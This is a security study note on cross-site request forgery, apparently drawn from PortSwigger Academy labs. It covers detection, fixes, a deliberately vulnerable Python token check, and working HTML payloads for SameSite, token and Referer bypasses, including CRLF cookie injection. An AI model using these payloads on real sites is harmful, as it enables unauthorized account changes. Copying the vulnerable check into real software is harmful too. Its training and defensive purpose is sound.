# Cross-site request forgery (CSRF)

[Back to index](../README.md) | Source: PortSwigger Web Security Academy, *CSRF*

Placeholders: `TARGET` is the vulnerable site, `EXPLOIT-SERVER` is a server you control and `COLLABORATOR` is your Burp Collaborator domain.

## Description

The attacker's page makes the victim's browser send a request to a site where the victim is logged in. The browser adds the cookies, so the site believes the victim wanted to do it.

**Three conditions are needed:**

1. An interesting action (change email, password or permissions).
2. The session depends only on something the browser sends by itself: cookies, HTTP Basic or certificates.
3. All parameters can be guessed.

| | CSRF | XSS |
| --- | --- | --- |
| Direction | One-way: you send but cannot read | Two-way: you send and read |
| Reach | Only unprotected actions | Almost everything the victim can do |

An XSS on the same origin makes CSRF tokens useless, because the script can read them.

**Site and origin are not the same**

| From | To | Same site | Same origin |
| --- | --- | --- | --- |
| `https://app.example.com` | `https://intranet.example.com` | Yes | No |
| `https://example.com` | `https://example.com:8080` | Yes | No |
| `http://example.com` | `https://example.com` | No (schemeful same-site, as in Chrome) | No |

**SameSite levels**

| Value | When the cookie travels from another site |
| --- | --- |
| `Strict` | Never |
| `Lax` | Only in `GET` with top-level navigation (Chrome's default) |
| `None` | Always, and requires `Secure` |

## How to detect it

Take the request for a sensitive action to Repeater and answer these questions:

| Test | If it is accepted |
| --- | --- |
| Is there no token? | Check only `SameSite` and `Referer` |
| Change the token's value | It is not validated |
| Remove the whole parameter | Validated only if present |
| Change `POST` to `GET` | Validated only in `POST` |
| Use the token of another account | Not tied to the session |
| Change token and cookie together | Tied to another cookie, or duplicated |
| Remove `Referer` | Validated only if present |
| `Referer: https://example.net/?TARGET` | It only looks for the text |

Then look at `Set-Cookie` in the login response, to know the `SameSite` level. Always check the final exploit **in a browser**, because Repeater does not apply `SameSite` or `Referrer-Policy`.

## How to fix or prevent it

1. **CSRF token**: unpredictable, tied to the session and validated **always**, whatever the method. If it is missing, reject the request.
2. Send it in a hidden field or header, not in the URL or only in a cookie.
3. `SameSite=Strict` by default. Lower to `Lax` only if necessary.
4. Do not change data with `GET`.
5. Put user-uploaded content on a **different site**, because `SameSite` does not protect from sibling subdomains.
6. Validating `Referer` alone is weak. As an extra layer, reject requests with `Sec-Fetch-Site: cross-site`, and compare `Origin` exactly.

Vulnerable:

```python
if request.method == 'POST' and 'csrf' in request.form:
    if request.form['csrf'] != request.cookies['csrf']:
        abort(403)
```

Fixed:

```python
expected = session.get('csrf')
token = request.form.get('csrf', '')
if not expected or not hmac.compare_digest(token.encode(), expected.encode()):
    abort(403)
```

Run this check on every request that changes state. Rejecting a session without a token matters: two empty values would be equal.

```text
Set-Cookie: session=...; Secure; HttpOnly; SameSite=Strict
```

## Techniques and payloads

### 1. Base template

**When:** there are no defences. In Burp Professional: "Engagement tools" > "Generate CSRF PoC".

```html
<form method="POST" action="https://TARGET/profile/email">
  <input type="hidden" name="email" value="test@example.com">
</form>
<script>document.forms[0].submit();</script>
```

If the action accepts `GET`, an image is enough: `<img src="https://TARGET/email/change?email=...">`.

Lab: CSRF vulnerability with no defenses (Apprentice)

### 2. The token is not always validated

**When:** changing the token fails, but one of these requests works:

- With `GET`: remove `method="POST"` from the template.
- Without the parameter: delete the **whole** field, not only its value.

Labs:

- CSRF where token validation depends on request method (Practitioner)
- CSRF where token validation depends on token being present (Practitioner)

### 3. The token is valid for any user

**When:** a token from your account works in another's session.

**Identify:** test it with two accounts. If tokens are single-use, intercept and drop your request to keep one unused.

```html
<input type="hidden" name="csrf" value="YOUR-UNUSED-TOKEN">
```

Lab: CSRF where token is not tied to user session (Practitioner)

### 4. The token depends on a cookie you can set

**When:** the token is compared with a cookie other than the session one. You need a way to **write cookies** in the victim's browser, such as CRLF injection.

**Identify:** a parameter appears in `Set-Cookie`. Try to add a line:

```text
/?search=test%0d%0aSet-Cookie:%20csrfKey=YOUR-KEY%3b%20Secure%3b%20SameSite=None
```

First set the cookie with an image, and send the form when it fails to load:

```html
<img src="https://TARGET/?search=test%0d%0aSet-Cookie:%20csrfKey=YOUR-KEY%3b%20Secure%3b%20SameSite=None" onerror="document.forms[0].submit()">
```

**Check that the browser accepts the cookie.** Current browsers reject `SameSite=None` without `Secure`, so the payload includes both. Browsers that block third-party cookies can still discard a cookie set through an image.

| Variant | What you need |
| --- | --- |
| Token tied to another cookie | Your own valid cookie and token pair |
| Token duplicated in cookie and parameter | Invent any value and use it in both |

Labs:

- CSRF where token is tied to non-session cookie (Practitioner)
- CSRF where token is duplicated in cookie (Practitioner)

### 5. SameSite Lax: use GET

**When:** the cookie is `Lax`, or has no attribute in Chrome.

**Identify:** the action works with `GET`, or the framework lets you override the method.

```html
<script>document.location="https://TARGET/profile/email?email=test@example.com&_method=POST";</script>
```

It must be top-level navigation, not `fetch` or an iframe.

Lab: SameSite Lax bypass via method override (Practitioner)

### 6. SameSite Strict: redirect within the site

**When:** JavaScript on the site redirects using a parameter. The second request starts from the site itself, so it includes the cookies. Redirects made by the server (`302`) do not work.

**Identify:** look in scripts for `location =` with URL data, and test path traversal.

```html
<script>document.location="https://TARGET/article/reply/done?articleId=1/../../profile/email?email=test%40example.com%26submit=1";</script>
```

Encode the inner `&` as `%26`.

Lab: SameSite Strict bypass via client-side redirect (Practitioner)

### 7. SameSite Strict: sibling domain

**When:** you find XSS in another subdomain of the same site. Requests from there include the `Strict` cookies.

**Identify:** look for subdomains in the `Access-Control-Allow-Origin` header, scripts and certificates.

```html
<script>document.location="https://SIBLING.TARGET/login?username=<URL-ENCODED-SCRIPT>&password=x";</script>
```

It can also be used to open a WebSocket as the victim. The script is in the [WebSockets note](websockets.md).

Lab: SameSite Strict bypass via sibling domain (Practitioner)

### 8. Weak Referer validation

**When:** requests with another `Referer` are rejected.

**If it is only validated when present**, remove it:

```html
<meta name="referrer" content="no-referrer">
```

**If it only looks for the domain in the text**, add it to your URL:

```html
<script>history.pushState("", "", "/?TARGET"); document.forms[0].submit();</script>
```

Browsers remove the query string by default, so your server must send this header:

```text
Referrer-Policy: unsafe-url
```

If it checks the start of the domain, use `TARGET.attacker.com`.

Labs:

- CSRF where Referer validation depends on header being present (Practitioner)
- CSRF with broken Referer validation (Practitioner)

## Beyond the Academy

Additions that do not come from the Academy.

### Chrome's two-minute exception

When a cookie has **no** `SameSite` attribute, Chrome applies `Lax` but still sends it in cross-site `POST` navigation during its first 2 minutes. If you can make the victim renew the session (for example, by opening the OAuth login), you gain that window. It does not apply to an explicit `SameSite=Lax`.

### Endpoints that expect JSON

A form can send text that looks like JSON, without preflight:

```html
<form method="POST" action="https://TARGET/api/email" enctype="text/plain">
  <input name='{"email":"test@example.com","x":"' value='"}'>
</form>
```

It works only if the server does not check the `Content-Type`. Also test `application/x-www-form-urlencoded`.

### Actions often forgotten

- **Login CSRF**: the victim ends up in the attacker's account and saves data there.
- Logout, linking social accounts (missing `state` in OAuth), and disabling 2FA.
- GraphQL accepting `GET` or forms.

### Headers that modern servers can check

`Sec-Fetch-Site: cross-site` and `Origin` show where the request comes from. Check what happens if they are missing.

### Avoiding false positives

- If authentication uses `Authorization: Bearer`, there is no classic CSRF: the browser does not add it by itself.
- Firefox and Safari have different defaults and tracking protection. Say which browser and version you used.
- CSRF without effect, such as changing the language, is usually not a valid finding.

## Review questions

Self-check questions on the causes, limits and defences of this topic. Click one to see its answer.

<details>
<summary>Why does <code>SameSite=Strict</code> not stop an attack from a sibling subdomain?</summary>

`SameSite` compares the registrable domain, not the origin. `blog.example.com` and `app.example.com` are the same site, so an XSS or a subdomain takeover on one can send requests with the cookies of the other. Tokens or an exact check of `Origin` cover that case.

</details>

<details>
<summary>Can an endpoint that expects JSON be vulnerable to CSRF?</summary>

Yes, if it accepts the same body with another content type. A form can send JSON-like text as `text/plain` without a preflight. If the server requires `application/json`, a cross-origin request needs a preflight that it can refuse.

</details>

<details>
<summary>What is the weakness of a token that is only compared with a cookie?</summary>

The server checks that two values match, not that it issued them. An attacker who can write a cookie, for example from a subdomain or through CRLF injection, sets both values. The token must be tied to the session, for example with an HMAC, and the `__Host-` prefix stops subdomains from setting that cookie.

</details>

<details>
<summary>Why can a <code>Lax</code> cookie still be sent in a cross-site request that changes data?</summary>

`Lax` allows top-level navigation with safe methods, so it fails if the application changes data with `GET` or accepts a method override. In Chrome, a cookie without an explicit attribute is also sent in cross-site `POST` navigation for two minutes after it is set.

</details>
